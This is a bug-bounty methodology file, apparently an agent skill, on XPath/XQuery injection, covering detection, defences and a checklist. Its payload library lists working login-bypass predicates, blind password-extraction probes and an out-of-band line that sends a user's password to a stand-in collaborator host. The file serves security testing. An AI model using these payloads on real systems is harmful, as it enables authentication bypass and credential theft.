---
name: bb-xpath-injection
description: "XPath/XQuery input: predicate injection, blind extraction, auth bypass."
---

# XPath / XQuery Injection — Bug Bounty Skill

## Overview

XPath and XQuery are to XML what SQL is to a relational database, and they carry the same injection
flaw. When an application builds a query by pasting untrusted input into the expression string, an
attacker who supplies query *syntax* instead of a plain value changes what the query means.

Two characteristic escalations:

- A login check that matches a name and password predicate becomes an **always-true predicate**, logging
  in as the first entry with no credential.
- A lookup scoped to one node can be **widened to walk the entire document**, returning records the
  caller should never see.

**XML documents have no table grants.** Once the expression is under attacker control, the whole document
is usually reachable — which is what makes this class punch above its frequency.

**The false-positive killer:** if the expression is a *fixed literal* and untrusted input is bound
through a variable resolver, or a precompiled expression with typed parameters, the input can only be a
value and the query structure is fixed. Name the evaluations where input is pasted into the string.

## Techniques & Methodology

### 1. Establish that the expression is concatenated, not parameterised

Locate every XPath/XQuery evaluation and read how its expression string is assembled. Parameterised
binding means no injection; string concatenation means there is.

### 2. Test boolean injection

Supply query syntax that makes the predicate always true:

```
' or '1'='1
' or 1=1 or 'a'='a
x' or count(/*)>0 or 'a'='b
```

A login that succeeds with no valid credential confirms it.

### 3. Test structural widening

Once structure is controllable, determine how much of the document the expression can walk:

- Does an always-true predicate return the **first node** in the document?
- Can a **union** or an **absolute path** reach nodes outside the intended scope?
- Can node names and counts be inferred?

This is what turns a bypass into data extraction.

### 4. Handle the blind case

When the response only reflects success or failure, confirm a **boolean channel**: an injected predicate
that is true for a guessed character and false otherwise, inferred one node and one character at a time.

Where the evaluator supports document or URL functions, check for an **out-of-band channel** that sends
inferred data to a host you control.

### 5. Check the defence that holds

- A **precompiled expression with typed parameters** (an `XPathExpression` with a variable resolver),
  not a string built by concatenation.
- Input validated against the expected value shape before binding.
- The document parsed without external entity resolution (see the XXE file — the two classes share the
  XML surface).

## Payload / Script Library

Always-true predicates:

```
' or '1'='1
' or 1=1 or 'a'='a
' or count(/*)>0 or 'a'='b
x' or '1'='1' or 'x'='x
```

Structural widening:

```
' or /*/user[1]/password or 'a'='b
' | //user/* | '
```

Blind boolean enumeration (one character at a time):

```
' or substring(//user[1]/password,1,1)='a' or 'a'='b
' or string-length(//user[1]/password)>5 or 'a'='b'
```

Out-of-band, where the evaluator supports document/URL functions:

```
' or document('https://COLLABORATOR.tld/'+//user[1]/password) or 'a'='b
```

## Tools

- **Burp Suite** — Repeater for the boolean probes; Intruder for blind character bisection.
- **An XPath evaluator locally** — to test expression syntax against the same engine before using it on
  a target.
- **An OOB listener** — for the document/URL-function channel.
- **The XML document itself** — read it wherever it is exposed, since knowing the node structure is what
  turns a boolean bypass into extraction.

## Testing Checklist

- [ ] Enumerate every XPath/XQuery evaluation.
- [ ] Determine whether the expression is concatenated or parameterised.
- [ ] Test an always-true predicate on any authentication or lookup query.
- [ ] Test whether an always-true predicate returns the first node in the document.
- [ ] Test union and absolute-path widening.
- [ ] Establish a boolean channel for blind cases.
- [ ] Test document/URL functions for an out-of-band channel.
- [ ] Check whether the expression is precompiled with a variable resolver.

## Notes & Edge Cases

- **Concatenation is the bug; parameter binding is the fix.** Check how the expression is built before
  assessing the input.
- **An always-true predicate usually returns the *first* node**, which is why it typically authenticates
  as the first user in the document — that is the expected behaviour of a confirmed finding.
- **No table grants means the whole document.** Unlike SQL, there is no privilege boundary between
  tables inside one XML document, so the reachable scope is the reachable document.
- **Blind extraction is slow but real.** One node and one character at a time from a success/failure
  difference is a confirmed finding.
- **Use test accounts and test data.** A confirming query can read other users' records out of the
  document.
- **XPath and XXE share the XML surface.** If the parser resolves external entities, you have both
  classes on the same endpoint — test each separately.
